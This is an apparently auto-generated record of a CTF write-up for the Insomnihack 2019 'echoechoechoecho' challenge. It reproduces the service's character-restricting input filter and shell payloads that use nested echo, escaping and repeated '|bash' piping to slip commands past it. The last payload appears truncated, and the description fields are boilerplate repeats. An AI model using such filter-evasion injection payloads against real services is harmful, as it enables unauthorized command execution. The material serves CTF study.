# echoechoechoecho, 216p, 18 solves

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3A816754E2246DD`
> Repository: p4-team/ctf
> Original path: 2019-01-19-insomnihack-quals/echoechoechoecho/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-01-19-insomnihack-quals/echoechoechoecho/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2019 01 19 Insomnihack Quals
**Difficulty:** 

## Description

Public 2019 01 19 insomnihack quals write-up for echoechoechoecho, 216p, 18 solves.

## Concept

Public 2019 01 19 insomnihack quals write-up for echoechoechoecho, 216p, 18 solves.

## Objective

Reproduce the documented solution for echoechoechoecho, 216p, 18 solves and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
if re.search(r'[^();+$\\= \']', payload.replace("echo", "")):
        bye("ERROR invalid characters")

    # real echolords probably wont need more special characters than this
    if payload.count("+") > 1 or \
            payload.count("'") > 1 or \
            payload.count(")") > 1 or \
            payload.count("(") > 1 or \
            payload.count("=") > 2 or \
            payload.count(";") > 3 or \
            payload.count(" ") > 30:
        bye("ERROR Too many special chars.")
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
payload += "|bash"*count
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
echo=\(; echo $echo$echo$echo$echo
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
echo=\=; echo echo$echo\\\;\; echo echo$echo\\\\+\$echo echo echo$echo\\\\\\\\\\\\\\\)\\\\\$echo echo echo$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\(\\\\\\\\\\\\\$echo echo echo$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\'\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo echo echo$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$$echo$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\$echo echo echo \\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-01-19-insomnihack-quals/echoechoechoecho/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-01-19-insomnihack-quals/echoechoechoecho/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
